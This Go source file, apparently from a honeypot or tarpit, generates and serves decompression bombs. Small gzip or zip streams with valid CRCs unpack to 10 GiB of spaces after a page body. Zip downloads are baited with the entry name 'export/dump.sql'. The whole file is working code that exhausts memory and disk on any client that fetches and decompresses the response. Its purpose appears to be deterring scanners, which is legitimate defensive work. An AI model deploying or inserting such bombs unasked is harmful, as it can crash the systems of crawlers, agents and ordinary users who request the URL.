package trap

import (
	"archive/zip"
	"bytes"
	"compress/flate"
	"encoding/binary"
	"hash/crc32"
	"io"
	"net/http"
)

const bombBlock = 1 << 20 // spaces per repeated block

// bomb streams a small payload that unpacks to a huge one. The compressed
// bytes come from one repeated block, so nothing large is held in memory.
type bomb struct {
	spaces   int64  // uncompressed filler bytes after the head
	block    []byte // one flate-compressed block of bombBlock spaces
	fullCRC  uint32 // crc32 of bombBlock spaces
	repeats  int64
	remain   int64 // leftover spaces after whole blocks
	remBlock []byte
	remCRC   uint32
}

func newBomb(spaces int64) *bomb {
	b := &bomb{spaces: spaces, repeats: spaces / bombBlock, remain: spaces % bombBlock}
	filler := bytes.Repeat([]byte{' '}, bombBlock)
	b.block = flateBlock(filler)
	b.fullCRC = crc32.ChecksumIEEE(filler)
	if b.remain > 0 {
		rem := filler[:b.remain]
		b.remBlock = flateBlock(rem)
		b.remCRC = crc32.ChecksumIEEE(rem)
	}
	return b
}

// flateBlock compresses b into one non-final, byte-aligned deflate block.
func flateBlock(b []byte) []byte {
	var buf bytes.Buffer
	zw, _ := flate.NewWriter(&buf, flate.BestCompression)
	zw.Write(b)
	zw.Flush() // ends the block on a byte boundary without a final marker
	return buf.Bytes()
}

var finalBlock = []byte{0x01, 0x00, 0x00, 0xff, 0xff} // empty, BFINAL=1

// writeDeflate streams head then the spaces as a raw deflate stream, and
// returns the uncompressed length and its crc32. Nothing big is buffered.
func (b *bomb) writeDeflate(w io.Writer, head []byte) (uncompressed int64, crc uint32, err error) {
	write := func(p []byte) bool {
		_, err = w.Write(p)
		return err == nil
	}
	headCRC := crc32.ChecksumIEEE(head)
	if !write(flateBlock(head)) {
		return 0, 0, err
	}
	for range b.repeats {
		if !write(b.block) {
			return 0, 0, err
		}
	}
	if b.remain > 0 && !write(b.remBlock) {
		return 0, 0, err
	}
	if !write(finalBlock) {
		return 0, 0, err
	}

	spacesCRC := crc32Combine(0, b.fullCRC, bombBlock)
	full := b.fullCRC
	for r := b.repeats; r > 1; r-- { // combine the identical blocks
		spacesCRC = crc32Combine(spacesCRC, full, bombBlock)
	}
	if b.repeats == 0 {
		spacesCRC = 0
	}
	if b.remain > 0 {
		spacesCRC = crc32Combine(spacesCRC, b.remCRC, b.remain)
	}
	crc = crc32Combine(headCRC, spacesCRC, b.spaces)
	return int64(len(head)) + b.spaces, crc, nil
}

func (b *bomb) WriteGzip(w io.Writer, head []byte) error {
	if _, err := w.Write([]byte{0x1f, 0x8b, 8, 0, 0, 0, 0, 0, 0, 0xff}); err != nil {
		return err
	}
	size, crc, err := b.writeDeflate(w, head)
	if err != nil {
		return err
	}
	var tail [8]byte
	binary.LittleEndian.PutUint32(tail[0:], crc)
	binary.LittleEndian.PutUint32(tail[4:], uint32(size))
	_, err = w.Write(tail[:])
	return err
}

// WriteZip writes a one-file zip whose entry is the raw deflate stream.
func (b *bomb) WriteZip(w io.Writer, name string, head []byte) error {
	var body bytes.Buffer
	size, crc, err := b.writeDeflate(&body, head)
	if err != nil {
		return err
	}
	zw := zip.NewWriter(w)
	fw, err := zw.CreateRaw(&zip.FileHeader{
		Name:               name,
		Method:             zip.Deflate,
		CRC32:              crc,
		CompressedSize64:   uint64(body.Len()),
		UncompressedSize64: uint64(size),
	})
	if err != nil {
		return err
	}
	if _, err := io.Copy(fw, &body); err != nil {
		return err
	}
	return zw.Close()
}

// crc32Combine returns the crc of a||b given crc(a), crc(b) and len(b), using
// the GF(2) method from zlib, without touching the data again.
func crc32Combine(crc1, crc2 uint32, len2 int64) uint32 {
	if len2 <= 0 {
		return crc1
	}
	var even, odd [32]uint32
	odd[0] = crc32.IEEE
	row := uint32(1)
	for i := 1; i < 32; i++ {
		odd[i] = row
		row <<= 1
	}
	gf2MatrixSquare(&even, &odd)
	gf2MatrixSquare(&odd, &even)
	for {
		gf2MatrixSquare(&even, &odd)
		if len2&1 != 0 {
			crc1 = gf2MatrixTimes(&even, crc1)
		}
		len2 >>= 1
		if len2 == 0 {
			break
		}
		gf2MatrixSquare(&odd, &even)
		if len2&1 != 0 {
			crc1 = gf2MatrixTimes(&odd, crc1)
		}
		len2 >>= 1
		if len2 == 0 {
			break
		}
	}
	return crc1 ^ crc2
}

func gf2MatrixTimes(mat *[32]uint32, vec uint32) uint32 {
	var sum uint32
	for i := 0; vec != 0; i++ {
		if vec&1 != 0 {
			sum ^= mat[i]
		}
		vec >>= 1
	}
	return sum
}

func gf2MatrixSquare(square, mat *[32]uint32) {
	for n := range 32 {
		square[n] = gf2MatrixTimes(mat, mat[n])
	}
}

// bomb serves a compression bomb: a zip for .zip paths, otherwise gzip when
// the client accepts it. Without gzip support a non-zip page is served plain.
func (e *Env) bomb(w http.ResponseWriter, r *http.Request, j Job) Result {
	const unpacked = 10 << 30
	b := newBomb(unpacked)
	head := j.Page.Body
	cw := &countingWriter{w: w, c: r.Context()}
	switch {
	case hasSuffix(j.Path, ".zip"):
		w.Header().Set("Content-Type", "application/zip")
		if cd := j.Page.Header.Get("Content-Disposition"); cd != "" {
			w.Header().Set("Content-Disposition", cd)
		}
		w.WriteHeader(j.Page.Status)
		if err := b.WriteZip(cw, "export/dump.sql", head); err != nil {
			return Result{Trap: "bomb", Bytes: cw.n, End: "client_gone"}
		}
	case acceptsGzip(r):
		w.Header().Set("Content-Encoding", "gzip")
		w.Header().Set("Content-Type", j.Page.Header.Get("Content-Type"))
		w.WriteHeader(j.Page.Status)
		if err := b.WriteGzip(cw, head); err != nil {
			return Result{Trap: "bomb", Bytes: cw.n, End: "client_gone"}
		}
	default:
		return e.plain(w, j, "none")
	}
	return Result{Trap: "bomb", Bytes: cw.n, End: "complete"}
}

type countingWriter struct {
	w http.ResponseWriter
	c ctxErr
	n int64
}

func (c *countingWriter) Write(p []byte) (int, error) {
	if c.c != nil && c.c.Err() != nil {
		return 0, c.c.Err()
	}
	n, err := c.w.Write(p)
	c.n += int64(n)
	if f, ok := c.w.(http.Flusher); ok {
		f.Flush()
	}
	return n, err
}

func acceptsGzip(r *http.Request) bool {
	for _, v := range r.Header.Values("Accept-Encoding") {
		if bytes.Contains([]byte(v), []byte("gzip")) {
			return true
		}
	}
	return false
}
